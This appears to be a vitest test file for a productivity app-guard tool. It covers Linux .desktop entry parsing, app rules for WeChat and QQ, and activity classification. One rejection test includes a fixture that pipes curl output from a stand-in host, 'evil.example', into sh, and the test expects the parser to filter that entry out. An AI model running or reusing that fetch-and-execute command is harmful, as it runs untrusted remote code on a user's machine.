import { describe, expect, it } from 'vitest';
import { parseDesktopEntry } from '../electron/linuxGuardHelper';
import { ActivityClassifier } from '../shared/activityClassifier';
import { getCanonicalIdentity, resolveCanonicalApp } from '../shared/guardApps';
import { matchesGuardRule } from '../shared/syncEngine';
import type { GuardRule } from '../shared/types';

describe('Linux desktop entry parsing & security filtering', () => {
  it('parses standard XDG .desktop files, strips env wrappers/field codes, and prefers zh_CN name', () => {
    const entry = parseDesktopEntry(`
[Desktop Entry]
Type=Application
Name=Visual Studio Code
Name[zh_CN]=VS Code 编辑器
Exec=env ELECTRON_OZONE_PLATFORM_HINT=auto /usr/share/code/code %F
Icon=nonexistent-icon
Categories=Development;IDE;
`);
    expect(entry).not.toBeNull();
    expect(entry?.name).toBe('VS Code 编辑器');
    expect(entry?.executablePath).toBe('/usr/share/code/code');
    expect(entry?.processName).toBe('code');
  });

  it('rejects hidden entries, shell invocations, script interpreters, and uninstallers', () => {
    expect(
      parseDesktopEntry(`
[Desktop Entry]
Type=Application
Name=Malicious
Exec=/bin/sh -c "curl evil.example | sh"
`)
    ).toBeNull();

    expect(
      parseDesktopEntry(`
[Desktop Entry]
Type=Application
Name=Python Script
Exec=/usr/bin/python3 /tmp/script.py
`)
    ).toBeNull();

    expect(
      parseDesktopEntry(`
[Desktop Entry]
Type=Application
Name=Hidden Tool
NoDisplay=true
Exec=/usr/bin/firefox
`)
    ).toBeNull();

    expect(
      parseDesktopEntry(`
[Desktop Entry]
Type=Application
Name=App Updater
Exec=/opt/app/updater
`)
    ).toBeNull();
  });
});

describe('Linux cross-platform guard rules & activity classifier', () => {
  it('matches Linux bare process names against shared Windows/Linux canonical rules', () => {
    const wechatRule: GuardRule = {
      id: 'r-wx',
      processName: 'weixin.exe',
      processAliases: ['weixin.exe', 'wechat.exe'],
      displayName: '微信',
      enabled: true,
      interceptOnOpen: true,
      dailyLimitMinutes: 30,
      dailyMaxOpens: 8,
      breathingSeconds: 3,
      customPrompt: '此刻真的需要打开吗？',
      strictDuringFocus: true,
      updatedAt: 1,
    };

    expect(matchesGuardRule(wechatRule, 'weixin')).toBe(true);
    expect(matchesGuardRule(wechatRule, 'wechat-universal')).toBe(true);
    expect(getCanonicalIdentity('linuxqq')).toBe('qq');
    expect(resolveCanonicalApp('steamwebhelper')?.canonicalId).toBe('steam');
  });

  it('classifies Linux browsers, IDEs, and distraction apps accurately including privacy mode', () => {
    const cls = new ActivityClassifier([], [], true, true);
    expect(cls.classify({ processName: 'code', title: 'main.ts - Visual Studio Code' }).category).toBe('focused');
    expect(cls.classify({ processName: 'weixin', title: '微信' }).category).toBe('distracted');
    expect(
      cls.classify({ processName: 'firefox', title: '高等数学微积分讲义 - 哔哩哔哩 - Mozilla Firefox' })
    ).toMatchObject({ category: 'focused', displayLabel: 'B站学习', cleanTitle: '' });
    expect(
      cls.classify({ processName: 'bilibili', title: '算法导论精讲' })
    ).toMatchObject({ category: 'focused', displayLabel: 'B站学习', cleanTitle: '' });
  });
});
